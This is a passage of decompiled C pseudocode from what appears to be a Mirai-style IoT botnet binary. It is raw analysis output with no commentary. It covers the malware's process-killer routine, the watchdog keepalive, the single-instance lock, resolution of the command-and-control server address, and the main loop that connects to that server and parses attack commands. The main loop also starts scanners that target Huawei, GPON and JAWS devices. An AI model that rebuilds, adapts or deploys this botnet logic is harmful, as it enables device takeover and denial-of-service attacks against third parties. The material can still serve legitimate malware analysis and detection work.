      (pcVar10 = strstr((char *)local_4f0,DAT_00013298), pcVar10 == (char *)0x0)) &&
     (iVar14 = iVar14 + 1, iVar14 == 3)) {
    return 1;
  }
  snprintf(acStack_c0,0x40,DAT_00013258,local_40f8);
  sVar6 = readlink(acStack_c0,local_40f0,0xfff);
  if (((0 < sVar6) && (pcVar10 = strstr(local_40f0,DAT_000132d4), pcVar10 != (char *)0x0)) &&
     ((((pcVar10 = strstr(acStack_20f0,DAT_00013284), pcVar10 != (char *)0x0 ||
        ((pcVar10 = strstr(acStack_20f0,DAT_00013288), pcVar10 != (char *)0x0 ||
         (pcVar10 = strstr(acStack_20f0,DAT_0001328c), pcVar10 != (char *)0x0)))) ||
       (pcVar10 = strstr(acStack_20f0,DAT_00013290), pcVar10 != (char *)0x0)) &&
      (iVar14 = iVar14 + 1, iVar14 == 3)))) {
    return 1;
  }
  snprintf(acStack_c0,0x40,DAT_000132d8,param_1);
  __stream = fopen(acStack_c0,DAT_000132dc);
  if (__stream == (FILE *)0x0) {
LAB_00012d74:
    if ((bVar1) && (iVar14 = iVar14 + 1, iVar14 == 3)) {
      return 1;
    }
  }
  else {
    iVar24 = 0;
    while (pcVar10 = fgets(acStack_2f0,0x100,__stream), pcVar10 != (char *)0x0) {
      if (iVar24 == 2) {
        fclose(__stream);
        goto LAB_00012d8c;
      }
      iVar24 = iVar24 + 1;
    }
    fclose(__stream);
    if (iVar24 == 0) goto LAB_00012d74;
  }
LAB_00012d8c:
  if ((((sStack_118.st_ctim.tv_sec != 0) &&
       (tVar13 = time((time_t *)0x0), tVar13 - sStack_118.st_ctim.tv_sec < 3)) &&
      ((pcVar10 = strstr(acStack_20f0,DAT_00013284), pcVar10 != (char *)0x0 ||
       (((pcVar10 = strstr(acStack_20f0,DAT_00013288), pcVar10 != (char *)0x0 ||
         (pcVar10 = strstr(acStack_20f0,DAT_0001328c), pcVar10 != (char *)0x0)) ||
        (pcVar10 = strstr(acStack_20f0,DAT_00013290), pcVar10 != (char *)0x0)))))) && (iVar14 == 2))
  {
    return 1;
  }
  iVar14 = *DAT_00013250;
  if (0x1ff < iVar14) {
LAB_00012ab8:
    piVar15 = DAT_00013254;
    memmove(DAT_00013254,DAT_00013254 + 4,0x1ff0);
    piVar15[0x7fc] = param_1;
    piVar15[0x7fe] = 0;
    piVar15[0x7ff] = 0;
    return 0;
  }
  piVar15 = (int *)(iVar14 * 0x10);
  piVar9 = (int *)((int)piVar15 + (int)DAT_00013254);
  iVar14 = iVar14 + 1;
  piVar17 = DAT_00013254;
LAB_00012588:
  *(int *)((int)piVar15 + (int)piVar17) = param_1;
  piVar15 = DAT_00013250;
  piVar9[2] = 0;
  piVar9[3] = 0;
  *piVar15 = iVar14;
  return 0;
}

// ---- killer_init @ 000132fc ----
void killer_init(void)

{
  int iVar1;
  undefined4 *puVar2;
  int *piVar3;
  __pid_t _Var4;
  time_t tVar5;
  FILE *__stream;
  char *pcVar6;
  DIR *__dirp;
  dirent *pdVar7;
  long __pid;
  ssize_t sVar8;
  long *__ptr;
  int __fd;
  long lVar9;
  char *pcVar10;
  uint extraout_r1;
  uint extraout_r1_00;
  uint extraout_r1_01;
  uint extraout_r1_02;
  uint extraout_r1_03;
  uint uVar11;
  char cVar12;
  char *pcVar13;
  char cVar14;
  int iVar15;
  undefined4 uVar16;
  undefined4 uVar17;
  undefined4 *puVar18;
  int iVar19;
  uintmax_t uVar20;
  char acStack_69c [1024];
  char local_29c;
  char local_29b [511];
  char acStack_9c [64];
  undefined4 local_5c [9];
  char *local_38;
  char *local_2c [2];
  
  _Var4 = fork();
  if (_Var4 != 0) {
    if (0 < _Var4) {
      *DAT_00013870 = _Var4;
    }
    return;
  }
  setsid();
  _Var4 = getpid();
  *DAT_00013874 = _Var4;
  tVar5 = time((time_t *)0x0);
  *DAT_00013878 = tVar5;
  sleep(5);
  iVar1 = DAT_0001387c;
  puVar18 = (undefined4 *)(DAT_0001387c + 0x1ff8);
LAB_00013370:
  do {
    tVar5 = time((time_t *)0x0);
    puVar2 = DAT_00013880;
    if (0x77 < tVar5 - *DAT_00013878) {
      *DAT_00013878 = tVar5;
      *DAT_00013884 = 0;
      *puVar2 = 0;
    }
    *DAT_00013888 = 0;
    pcVar6 = DAT_00013890;
    iVar15 = DAT_0001388c;
    do {
      __stream = fopen(pcVar6,DAT_00013894);
      if (__stream != (FILE *)0x0) {
        pcVar6 = fgets(&local_29c,0x200,__stream);
        if (pcVar6 != (char *)0x0) {
LAB_000133e8:
          pcVar6 = fgets(&local_29c,0x200,__stream);
          if (pcVar6 != (char *)0x0) {
            do {
              if (0x7f < *DAT_00013888) break;
              iVar19 = 0;
              pcVar6 = &local_29c;
              cVar12 = local_29c;
              cVar14 = local_29c;
              if (local_29c != '\0') {
                cVar14 = '\x01';
              }
              while (cVar14 != '\0') {
                while (cVar12 == '\t' || cVar12 == ' ') {
                  pcVar6 = pcVar6 + 1;
                  cVar12 = *pcVar6;
                }
                if (cVar12 == '\0') break;
                pcVar10 = pcVar6;
                if (((cVar12 != ' ') && (cVar12 != '\t')) && (pcVar13 = pcVar6, cVar12 != '\n')) {
                  while( true ) {
                    pcVar13 = pcVar13 + 1;
                    cVar12 = *pcVar13;
                    cVar14 = cVar12;
                    if (cVar12 != '\0') {
                      cVar14 = '\x01';
                    }
                    pcVar10 = pcVar13;
                    if (cVar12 == ' ' || cVar12 == '\0') break;
                    if ((cVar12 == '\t') || (cVar12 == '\n')) goto LAB_000134a8;
                  }
                  if (cVar14 == '\0') goto LAB_000134b0;
                }
LAB_000134a8:
                pcVar13 = pcVar10 + 1;
                *pcVar10 = '\0';
LAB_000134b0:
                local_5c[iVar19] = pcVar6;
                cVar12 = *pcVar13;
                iVar19 = iVar19 + 1;
                cVar14 = cVar12;
                if (cVar12 != '\0') {
                  cVar14 = '\x01';
                }
                pcVar6 = pcVar13;
                if (0xb < iVar19) {
                  cVar14 = '\0';
                }
              }
              if ((iVar19 < 10) || (uVar20 = strtouq(local_38,(char **)0x0,10), uVar20 == 0))
              goto LAB_000133e8;
              iVar19 = *DAT_00013888;
              *(uintmax_t *)(iVar19 * 8 + DAT_00013898) = uVar20;
              *DAT_00013888 = iVar19 + 1;
              pcVar6 = fgets(&local_29c,0x200,__stream);
              if (pcVar6 == (char *)0x0) break;
            } while( true );
          }
        }
        fclose(__stream);
      }
      pcVar6 = *(char **)(iVar15 + 4);
    } while ((pcVar6 != (char *)0x0) && (iVar15 = iVar15 + 4, *DAT_00013888 < 0x80));
    iVar15 = 0;
    do {
      __dirp = opendir(DAT_0001389c);
      if (__dirp != (DIR *)0x0) goto LAB_00013580;
      iVar15 = iVar15 + 1;
      sleep(10);
    } while (iVar15 < 5);
  } while( true );
LAB_00013580:
  pdVar7 = readdir(__dirp);
  if (pdVar7 != (dirent *)0x0) {
    do {
      if ((9 < (byte)pdVar7->d_name[0] - 0x30) ||
         (__pid = strtol(pdVar7->d_name,(char **)0x0,10), __pid < 2)) goto LAB_00013580;
      snprintf(acStack_9c,0x40,DAT_000138a0,__pid);
      iVar15 = open(acStack_9c,0);
      uVar11 = extraout_r1;
      if (iVar15 == -1) {
LAB_00013674:
        uVar20 = (ulonglong)uVar11 << 0x20;
        uVar17 = 0;
      }
      else {
        sVar8 = read(iVar15,acStack_69c,0x3ff);
        close(iVar15);
        uVar11 = extraout_r1_00;
        if ((((sVar8 < 0) || (acStack_69c[sVar8] = '\0', sVar8 == 0)) ||
            (pcVar6 = rindex(acStack_69c,0x29), uVar11 = extraout_r1_01, pcVar6 == (char *)0x0)) ||
           (pcVar6 = strtok(pcVar6 + 1,DAT_000138a4), uVar11 = extraout_r1_02, pcVar6 == (char *)0x0
           )) goto LAB_00013674;
        iVar15 = 1;
        do {
          pcVar6 = strtok((char *)0x0,DAT_000138a4);
          iVar15 = iVar15 + 1;
          uVar11 = extraout_r1_03;
          if (pcVar6 == (char *)0x0) goto LAB_00013674;
        } while (iVar15 != 0x14);
        uVar20 = strtouq(pcVar6,(char **)0x0,10);
        uVar17 = (undefined4)(uVar20 >> 0x20);
      }
      uVar16 = (undefined4)uVar20;
      iVar15 = inspect_pid(__pid,(int)(uVar20 >> 0x20),uVar16,uVar17);
      if (iVar15 == 0) goto LAB_00013580;
      __ptr = (long *)malloc(0x800);
      if (__ptr == (long *)0x0) {
        kill(__pid,9);
      }
      else {
        *__ptr = __pid;
        iVar15 = 1;
        iVar19 = 0;
        do {
          _Var4 = __ptr[iVar19];
          kill(_Var4,9);
          snprintf(acStack_9c,0x40,DAT_000138a8,_Var4,_Var4);
          __fd = open(acStack_9c,0);
          iVar19 = iVar19 + 1;
          if (__fd != -1) {
            sVar8 = read(__fd,acStack_69c,0x3ff);
            close(__fd);
            if ((-1 < sVar8) && (acStack_69c[sVar8] = '\0', sVar8 != 0)) {
              local_2c[0] = (char *)0x0;
              pcVar10 = acStack_69c;
              pcVar6 = DAT_000138a4;
              while (pcVar6 = strtok_r(pcVar10,pcVar6,local_2c), pcVar6 != (char *)0x0) {
                lVar9 = strtol(pcVar6,(char **)0x0,10);
                pcVar6 = DAT_000138a4;
                pcVar10 = (char *)0x0;
                if (iVar15 < 0x200 && 0 < lVar9) {
                  __ptr[iVar15] = lVar9;
                  iVar15 = iVar15 + 1;
                }
              }
            }
          }
        } while (iVar19 < iVar15);
        free(__ptr);
      }
      iVar15 = *DAT_00013884;
      if (0x1ff < iVar15) {
        memmove(DAT_0001387c,DAT_0001387c + 0x10,0x1ff0);
        iVar15 = DAT_0001387c;
        *puVar18 = uVar16;
        *(undefined4 *)(iVar1 + 0x1ffc) = uVar17;
        *(long *)(iVar15 + 0x1ff0) = __pid;
        goto LAB_00013580;
      }
      iVar19 = iVar15 * 0x10 + DAT_0001387c;
      *(long *)(iVar15 * 0x10 + DAT_0001387c) = __pid;
      piVar3 = DAT_00013884;
      *(undefined4 *)(iVar19 + 8) = uVar16;
      *(undefined4 *)(iVar19 + 0xc) = uVar17;
      *piVar3 = iVar15 + 1;
      pdVar7 = readdir(__dirp);
      if (pdVar7 == (dirent *)0x0) break;
    } while( true );
  }
  closedir(__dirp);
  sleep(5);
  goto LAB_00013370;
}

// ---- anti_gdb_entry @ 000138ac ----

void anti_gdb_entry(void)

{
  *DAT_000138c0 = DAT_000138bc;
  return;
}

// ---- ensure_single_instance @ 000138c4 ----

void ensure_single_instance(void)

{
  int *piVar1;
  char *pcVar2;
  int iVar3;
  uint uVar4;
  int *piVar5;
  sockaddr local_2c;
  undefined4 local_1c;
  
  local_1c = 1;
  iVar3 = socket(2,1,0);
  piVar1 = DAT_00013a18;
  *DAT_00013a18 = iVar3;
  if (iVar3 != -1) {
    setsockopt(iVar3,1,2,&local_1c,4);
    iVar3 = *piVar1;
    uVar4 = fcntl(iVar3,3,0);
    fcntl(iVar3,4,uVar4 | 0x800);
    pcVar2 = DAT_00013a1c;
    if (*DAT_00013a1c == '\0') {
      local_2c.sa_data._2_4_ = *(undefined4 *)DAT_00013a20;
    }
    else {
      local_2c.sa_data[2] = '\x7f';
      local_2c.sa_data[3] = '\0';
      local_2c.sa_data[4] = '\0';
      local_2c.sa_data[5] = '\x01';
    }
    local_2c.sa_data[0] = -0x4c;
    local_2c.sa_data[1] = 'M';
    piVar5 = __GI___errno_location();
    *piVar5 = 0;
    local_2c.sa_family = 2;
    iVar3 = bind(*piVar1,&local_2c,0x10);
    if (iVar3 == -1) {
      if ((*piVar5 == 99) && (*pcVar2 != '\0')) {
        *DAT_00013a1c = '\0';
      }
      local_2c.sa_data[2] = '\0';
      local_2c.sa_data[3] = '\0';
      local_2c.sa_data[4] = '\0';
      local_2c.sa_data[5] = '\0';
      local_2c.sa_family = 2;
      local_2c.sa_data[0] = -0x4c;
      local_2c.sa_data[1] = 'M';
      connect(*piVar1,&local_2c,0x10);
      sleep(5);
      close(*piVar1);
      killer_kill_by_port(0x4db4);
      ensure_single_instance();
    }
    else {
      listen(*DAT_00013a18,1);
    }
  }
  return;
}

// ---- resolve_cnc_addr @ 00013a24 ----

void resolve_cnc_addr(void)

{
  int iVar1;
  undefined1 *puVar2;
  undefined4 uVar3;
  int extraout_r1;
  int iVar4;
  
  table_unlock_val(0x28);
  table_retrieve_val(0x28,0);
  puVar2 = (undefined1 *)resolv_lookup();
  table_lock_val(0x28);
  if (puVar2 != (undefined1 *)0x0) {
    iVar4 = *(int *)(puVar2 + 4);
    uVar3 = rand_next();
    __aeabi_uidivmod(uVar3,*puVar2);
    iVar1 = DAT_00013a8c;
    *(undefined4 *)(DAT_00013a8c + 4) = *(undefined4 *)(iVar4 + extraout_r1 * 4);
    resolv_entries_free(puVar2);
    *(undefined2 *)(iVar1 + 2) = 0x12e9;
  }
  return;
}

// ---- ioctl_keepalive @ 00013a90 ----

void ioctl_keepalive(void)

{
  __pid_t _Var1;
  char *pcVar2;
  int __fd;
  undefined4 local_14 [2];
  
  _Var1 = fork();
  *DAT_00013ccc = _Var1;
  if (0 < _Var1 || _Var1 == -1) {
    return;
  }
  local_14[0] = 1;
  table_unlock_val(0x13);
  table_unlock_val(0x14);
  table_unlock_val(0x15);
  table_unlock_val(0x16);
  table_unlock_val(0x17);
  table_unlock_val(0x18);
  table_unlock_val(0x19);
  table_unlock_val(0x1a);
  table_unlock_val(0x1b);
  pcVar2 = (char *)table_retrieve_val(0x13,0);
  __fd = open(pcVar2,2);
  if (__fd == -1) {
    pcVar2 = (char *)table_retrieve_val(0x14,0);
    __fd = open(pcVar2,2);
    if (__fd == -1) {
      pcVar2 = (char *)table_retrieve_val(0x15,0);
      __fd = open(pcVar2,2);
      if (__fd == -1) {
        pcVar2 = (char *)table_retrieve_val(0x16,0);
        __fd = open(pcVar2,2);
        if (__fd == -1) {
          pcVar2 = (char *)table_retrieve_val(0x17,0);
          __fd = open(pcVar2,2);
          if (__fd == -1) {
            pcVar2 = (char *)table_retrieve_val(0x18,0);
            __fd = open(pcVar2,2);
            if (__fd == -1) {
              pcVar2 = (char *)table_retrieve_val(0x19,0);
              __fd = open(pcVar2,2);
              if (__fd == -1) {
                pcVar2 = (char *)table_retrieve_val(0x1a,0);
                __fd = open(pcVar2,2);
                if (__fd == -1) {
                  pcVar2 = (char *)table_retrieve_val(0x1b,0);
                  __fd = open(pcVar2,2);
                  if (__fd == -1) {
                    table_lock_val(0x13);
                    table_lock_val(0x14);
                    table_lock_val(0x15);
                    table_lock_val(0x16);
                    table_lock_val(0x17);
                    table_lock_val(0x18);
                    table_lock_val(0x19);
                    table_lock_val(0x1a);
                    table_lock_val(0x1b);
                    exit(0);
                  }
                }
              }
            }
          }
        }
      }
    }
  }
  ioctl(__fd,0x80045704,local_14);
  do {
    ioctl(__fd,0x80045705,0);
    sleep(10);
  } while( true );
}

// ---- main @ 00013cd0 ----

undefined4 main(int param_1,undefined4 *param_2)

{
  sockaddr *psVar1;
  undefined4 *puVar2;
  uint *puVar3;
  uint *puVar4;
  undefined1 uVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  void *__buf;
  __pid_t _Var9;
  uint uVar10;
  int *piVar11;
  ssize_t sVar12;
  uint uVar13;
  int extraout_r1;
  undefined4 uVar14;
  int local_59c;
  undefined1 auStack_598 [1024];
  fd_set local_198;
  fd_set local_118;
  undefined1 auStack_98 [32];
  undefined1 auStack_78 [32];
  sockaddr sStack_58;
  timeval local_48;
  timeval tStack_40;
  socklen_t local_38;
  socklen_t local_34;
  size_t local_30;
  ushort local_2a [3];
  
  local_30 = 0;
  sigemptyset((sigset_t *)&tStack_40);
  sigaddset((sigset_t *)&tStack_40,2);
  sigprocmask(0,(sigset_t *)&tStack_40,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,DAT_0001443c);
  uVar6 = util_local_addr();
  puVar2 = DAT_00014444;
  psVar1 = DAT_00014440;
  builtin_strncpy(psVar1->sa_data + 2,"\x1f85B",4);
  *puVar2 = uVar6;
  psVar1->sa_data[0] = '\0';
  psVar1->sa_data[1] = '\x17';
  psVar1->sa_family = 2;
  table_init();
  puVar2 = DAT_00014448;
  *DAT_00014448 = DAT_0001444c;
  ensure_single_instance();
  rand_init();
  util_zero(auStack_98,0x20);
  if ((param_1 == 2) && (iVar7 = util_strlen(param_2[1]), iVar7 < 0x20)) {
    util_strcpy(auStack_98,param_2[1]);
    uVar14 = param_2[1];
    uVar6 = util_strlen(uVar14);
    util_zero(uVar14,uVar6);
  }
  util_strcpy(*param_2,DAT_00014450);
  uVar6 = rand_next();
  iVar7 = util_strlen(*param_2);
  iVar8 = util_strlen(*param_2);
  __aeabi_uidivmod(uVar6,0x14 - iVar7);
  rand_alphastr(auStack_78,iVar8 + extraout_r1);
  auStack_78[iVar8 + extraout_r1] = 0;
  prctl(0xf,DAT_00014454);
  table_unlock_val(1);
  __buf = (void *)table_retrieve_val(1,&local_30);
  write(1,__buf,local_30);
  write(1,DAT_00014458,1);
  table_lock_val(1);
  _Var9 = fork();
  if (0 < _Var9) {
    return 0;
  }
  _Var9 = setsid();
  close(0);
  close(1);
  close(2);
  attack_init();
  ioctl_keepalive();
  puVar3 = DAT_0001445c;
  scanner_init();
  jaws_scanner();
  huaweiscanner_scanner_init();
  gpon443_scanner();
  killer_init();
  local_59c = 0;
LAB_00013ee4:
  while( true ) {
    do {
      while( true ) {
        do {
          puVar4 = DAT_0001445c;
          local_118.fds_bits[0] = 0;
          iVar7 = 4;
          do {
            iVar8 = iVar7;
            *(undefined4 *)((int)local_118.fds_bits + iVar8) = 0;
            iVar7 = iVar8 + 4;
          } while (iVar8 + 4 != 0x80);
          local_198.fds_bits[0] = 0;
          iVar8 = iVar8 + -0x78;
          do {
            *(undefined4 *)((int)local_198.fds_bits + iVar8) = 0;
            iVar8 = iVar8 + 4;
          } while (iVar8 != 0x80);
          uVar10 = *DAT_00014460;
          if (uVar10 != 0xffffffff) {
            local_118.fds_bits[uVar10 >> 5] = local_118.fds_bits[uVar10 >> 5] | 1 << (uVar10 & 0x1f)
            ;
          }
          if (*puVar3 == 0xffffffff) {
            uVar10 = socket(2,1,0);
            *puVar4 = uVar10;
            if (uVar10 != 0xffffffff) {
              uVar13 = fcntl(uVar10,3,0);
              fcntl(uVar10,4,uVar13 | 0x800);
              if ((code *)*puVar2 != (code *)0x0) {
                (*(code *)*puVar2)();
              }
              psVar1 = DAT_00014440;
              uVar10 = *puVar4;
              *DAT_00014464 = '\x01';
              connect(uVar10,psVar1,0x10);
            }
          }
          if (*DAT_00014464 == '\0') {
            uVar10 = *puVar3;
            local_118.fds_bits[uVar10 >> 5] = local_118.fds_bits[uVar10 >> 5] | 1 << (uVar10 & 0x1f)
            ;
          }
          else {
            uVar10 = *puVar3;
            local_198.fds_bits[uVar10 >> 5] = local_198.fds_bits[uVar10 >> 5] | 1 << (uVar10 & 0x1f)
            ;
          }
          if ((int)uVar10 < (int)*DAT_00014460) {
            uVar10 = *DAT_00014460;
          }
          local_48.tv_sec = 10;
          local_48.tv_usec = 0;
          iVar7 = select(uVar10 + 1,&local_118,&local_198,(fd_set *)0x0,&local_48);
        } while (iVar7 == -1);
        if (iVar7 == 0) {
          iVar7 = local_59c +
                  ((int)((ulonglong)((longlong)DAT_00014468 * (longlong)local_59c) >> 0x20) -
                  (local_59c >> 0x1f)) * -6;
          local_59c = local_59c + 1;
          local_2a[0] = 0;
          if (iVar7 == 0) {
            send(*puVar3,local_2a,2,0x4000);
          }
        }
        puVar4 = DAT_0001445c;
        uVar10 = *DAT_00014460;
        if ((uVar10 != 0xffffffff) &&
           ((local_118.fds_bits[uVar10 >> 5] >> (uVar10 & 0x1f) & 1U) != 0)) {
          local_34 = 0x10;
          accept(uVar10,&sStack_58,&local_34);
          scanner_kill();
          huaweiscanner_scanner_kill();
          gpon443_kill();
          jaws_kill();
          killer_kill();
          attack_kill_all();
          kill(-_Var9,9);
          exit(0);
        }
        if (*DAT_00014464 == '\0') break;
        uVar10 = *puVar3;
        iVar7 = local_198.fds_bits[uVar10 >> 5];
        *DAT_00014464 = '\0';
        puVar4 = DAT_0001445c;
        if ((iVar7 >> (uVar10 & 0x1f) & 1U) == 0) {
          if (uVar10 != 0xffffffff) {
            close(uVar10);
          }
          *puVar4 = 0xffffffff;
          sleep(1);
        }
        else {
          local_34 = 0;
          local_38 = 4;
          getsockopt(uVar10,1,4,&local_34,&local_38);
          if (local_34 == 0) {
            uVar5 = util_strlen(auStack_98);
            local_2a[0] = CONCAT11(local_2a[0]._1_1_,uVar5);
            uVar6 = util_local_addr();
            *DAT_00014444 = uVar6;
            send(*puVar4,DAT_00014470,4,0x4000);
            send(*puVar4,local_2a,1,0x4000);
            if ((byte)local_2a[0] != 0) {
              send(*puVar4,auStack_98,(uint)(byte)local_2a[0],0x4000);
            }
          }
          else {
            close(*puVar4);
            *puVar4 = 0xffffffff;
            uVar10 = rand_next();
            sleep(uVar10 + (uint)((ulonglong)uVar10 * (ulonglong)DAT_0001446c >> 0x23) * -10 + 1);
          }
        }
      }
      uVar10 = *puVar3;
    } while ((uVar10 == 0xffffffff) ||
            ((local_118.fds_bits[uVar10 >> 5] >> (uVar10 & 0x1f) & 1U) == 0));
    local_2a[0] = 0;
    piVar11 = __GI___errno_location();
    *piVar11 = 0;
    sVar12 = recv(*puVar4,local_2a,2,0x4002);
    if (sVar12 == -1) goto LAB_0001434c;
    if (sVar12 == 0) break;
    if (local_2a[0] == 0) {
      recv(*puVar4,local_2a,2,0x4000);
    }
    else {
      uVar10 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
      local_2a[0] = (ushort)uVar10;
      if (uVar10 < 0x401) {
        *piVar11 = 0;
        sVar12 = recv(*puVar4,auStack_598,uVar10,0x4002);
        if (sVar12 == -1) goto LAB_0001434c;
        if (sVar12 == 0) break;
        recv(*puVar4,local_2a,2,0x4000);
        uVar10 = (uint)(local_2a[0] >> 8) | (local_2a[0] & 0xff) << 8;
        local_2a[0] = (ushort)uVar10;
        recv(*puVar4,auStack_598,uVar10,0x4000);
        if (local_2a[0] != 0) {
          attack_parse(auStack_598);
        }
      }
      else {
        close(*puVar4);
        *puVar4 = 0xffffffff;
      }
    }
  }
LAB_0001435c:
  if (*puVar3 != 0xffffffff) {
    close(*puVar3);
  }
  *DAT_0001445c = 0xffffffff;
  sleep(1);
  goto LAB_00013ee4;
LAB_0001434c:
  if (*piVar11 == 4 || *piVar11 == 0xb) goto LAB_00013ee4;
  goto LAB_0001435c;
}

// ---- rand_next @ 00014474 ----

void rand_next(void)

{
  uint *puVar1;
  uint *puVar2;
  uint *puVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  
  puVar3 = DAT_000144cc;
  puVar2 = DAT_000144c8;
  puVar1 = DAT_000144c4;
  uVar4 = *DAT_000144c4;
  uVar5 = *DAT_000144c0 ^ *DAT_000144c0 << 0xb;
  uVar6 = *DAT_000144cc;
  *DAT_000144c0 = *DAT_000144c8;
  *puVar2 = uVar6;
  *puVar3 = uVar4;
  *puVar1 = uVar4 ^ uVar4 >> 0x13 ^ uVar5 ^ uVar5 >> 8;
  return;
}

// ---- rand_init @ 000144d0 ----

void rand_init(void)

{
  uint *puVar1;
  uint *puVar2;
  time_t tVar3;
  uint uVar4;
  uint uVar5;
  
  tVar3 = time((time_t *)0x0);
  *DAT_00014528 = tVar3;
  uVar4 = getpid();
  uVar5 = getppid();
  puVar1 = DAT_0001452c;
  *DAT_0001452c = uVar5 ^ uVar4;
  uVar4 = clock();
  puVar2 = DAT_00014534;
  *DAT_00014530 = uVar4 ^ *puVar1;
  *puVar2 = uVar4;
  return;
}

// ---- rand_alphastr @ 00014538 ----

void rand_alphastr(char *param_1,uint param_2)

{
  char cVar1;
  char cVar2;
  char cVar3;
  uint *puVar4;
  uint *puVar5;
  uint *puVar6;
  uint *puVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  char acStack_49 [37];
  
  memcpy(acStack_49,DAT_0001465c,0x21);
  puVar7 = DAT_00014660;
  if (0 < (int)param_2) {
    uVar9 = *DAT_0001466c;
    uVar10 = *DAT_00014660;
    uVar11 = *DAT_00014664;
    uVar12 = *DAT_00014668;
    do {
      uVar13 = uVar12;
      uVar12 = uVar11;
      uVar11 = uVar10;
      uVar9 = uVar9 ^ uVar9 << 0xb;
      uVar8 = uVar11 ^ uVar11 >> 0x13 ^ uVar9;
      uVar10 = uVar8 ^ uVar9 >> 8;
      if (param_2 < 4) {
        uVar9 = (uint)((ulonglong)uVar10 * (ulonglong)DAT_00014670 >> 0x23);
        param_2 = param_2 - 1;
        *param_1 = (char)uVar10 - ((char)(uVar9 << 5) + (char)uVar9);
        param_1 = param_1 + 1;
        puVar4 = DAT_00014664;
        puVar5 = DAT_00014668;
        puVar6 = DAT_0001466c;
      }
      else {
        cVar1 = acStack_49[(uVar10 << 0x10) >> 0x1b];
        *param_1 = acStack_49[(uVar10 & 0xff) >> 3];
        cVar2 = acStack_49[(uVar10 << 8) >> 0x1b];
        cVar3 = acStack_49[uVar8 >> 0x1b];
        param_2 = param_2 - 4;
        param_1[1] = cVar1;
        param_1[3] = cVar3;
        param_1[2] = cVar2;
        param_1 = param_1 + 4;
        puVar4 = DAT_00014664;
        puVar5 = DAT_00014668;
        puVar6 = DAT_0001466c;
      }
      uVar9 = uVar13;
      DAT_00014664 = puVar4;
      DAT_00014668 = puVar5;
      DAT_0001466c = puVar6;
    } while (0 < (int)param_2);
    *puVar7 = uVar10;
    *puVar4 = uVar11;
    *puVar5 = uVar12;
    *puVar6 = uVar13;
  }
  return;
}

// ---- rand_str @ 00014674 ----

void rand_str(uint *param_1,int param_2)

{
  uint *puVar1;
  uint *puVar2;
  uint *puVar3;
  uint *puVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint *puVar11;
  uint uVar12;
  bool bVar13;
  
  puVar4 = DAT_0001474c;
  puVar3 = DAT_00014748;
  puVar2 = DAT_00014744;
  puVar1 = DAT_00014740;
  if (0 < param_2) {
    uVar7 = *DAT_00014748;
    uVar5 = *DAT_00014744;
    uVar8 = *DAT_0001474c;
    uVar9 = *DAT_00014740;
    do {
      uVar12 = uVar9;
      uVar10 = uVar5;
      uVar6 = uVar7;
      uVar7 = uVar8 ^ uVar8 << 0xb;
      uVar9 = uVar12 ^ uVar12 >> 0x13 ^ uVar7 ^ uVar7 >> 8;
      if (param_2 < 4) {
        uVar7 = uVar8 ^ uVar8 << 0xb;
        bVar13 = param_2 == 1;
        uVar9 = uVar12 ^ uVar12 >> 0x13 ^ uVar7 ^ uVar7 >> 8;
        param_2 = param_2 + -2;
        if (bVar13) {
          uVar8 = uVar8 ^ uVar8 << 0xb;
          uVar7 = uVar12 ^ uVar12 >> 0x13 ^ uVar8 ^ uVar8 >> 8;
          *puVar4 = uVar6;
          *puVar3 = uVar10;
          *puVar2 = uVar12;
          *puVar1 = uVar7;
          *(char *)param_1 = (char)uVar7;
          return;
        }
        puVar11 = (uint *)((int)param_1 + 2);
        *(short *)param_1 = (short)uVar9;
      }
      else {
        puVar11 = param_1 + 1;
        *param_1 = uVar9;
        param_2 = param_2 + -4;
      }
      uVar7 = uVar10;
      uVar5 = uVar12;
      param_1 = puVar11;
      uVar8 = uVar6;
    } while (0 < param_2);
    *puVar1 = uVar9;
    *puVar2 = uVar12;
    *puVar3 = uVar10;
    *puVar4 = uVar6;
  }
  return;
}

// ---- resolv_entries_free @ 00014750 ----

void resolv_entries_free(void *param_1)

{
  if (param_1 != (void *)0x0) {
    if (*(void **)((int)param_1 + 4) != (void *)0x0) {
      free(*(void **)((int)param_1 + 4));
    }
    free(param_1);
  }
  return;
}

// ---- resolv_lookup @ 00014778 ----

byte * resolv_lookup(int param_1)

{
  byte *pbVar1;
  char cVar2;
  byte bVar3;
  bool bVar4;
  undefined4 uVar5;
  byte *__ptr;
  int iVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  void *pvVar10;
  char *pcVar11;
  byte *pbVar12;
  byte *pbVar13;
  char cVar14;
  char *pcVar15;
  ushort uVar16;
  char *pcVar17;
  int iVar18;
  uint uVar19;
  byte abStackY_d0c4 [256];
  byte abStackY_cfc4 [48876];
  ushort auStack_10c4 [6];
  char acStack_10b8 [5];
  byte abStack_10b3 [2031];
  undefined2 local_8c4;
  undefined2 local_8c2;
  undefined2 local_8c0;
  char local_8b8;
  char local_8b7 [2035];
  fd_set local_c4;
  sockaddr local_44;
  timeval local_34;
  undefined4 local_2c;
  
  __ptr = (byte *)calloc(1,8);
  iVar6 = util_strlen(param_1);
  pcVar17 = &local_8b8;
  iVar18 = 0;
  pcVar11 = local_8b7;
  cVar14 = '\0';
  pcVar15 = pcVar17;
  while( true ) {
    pcVar11 = pcVar11 + 1;
    if ((iVar6 + 1) - iVar18 < 1) break;
    cVar2 = *(char *)(iVar18 + param_1);
    if (cVar2 == '\0' || cVar2 == '.') {
      *pcVar15 = cVar14;
      cVar14 = '\0';
      pcVar15 = pcVar11 + -1;
    }
    else {
      pcVar11[-1] = cVar2;
      cVar14 = cVar14 + '\x01';
    }
    iVar18 = iVar18 + 1;
  }
  pcVar11[-1] = '\0';
  iVar6 = util_strlen(pcVar17);
  local_44.sa_data[10] = '\0';
  local_44.sa_data[0xb] = '\0';
  local_44.sa_data[0xc] = '\0';
  local_44.sa_data[0xd] = '\0';
  local_44.sa_family = 0;
  local_44.sa_data[0] = '\0';
  local_44.sa_data[1] = '\0';
  local_44.sa_data[2] = '\0';
  local_44.sa_data[3] = '\0';
  local_44.sa_data[4] = '\0';
  local_44.sa_data[5] = '\0';
  local_44.sa_data[6] = '\0';
  local_44.sa_data[7] = '\0';
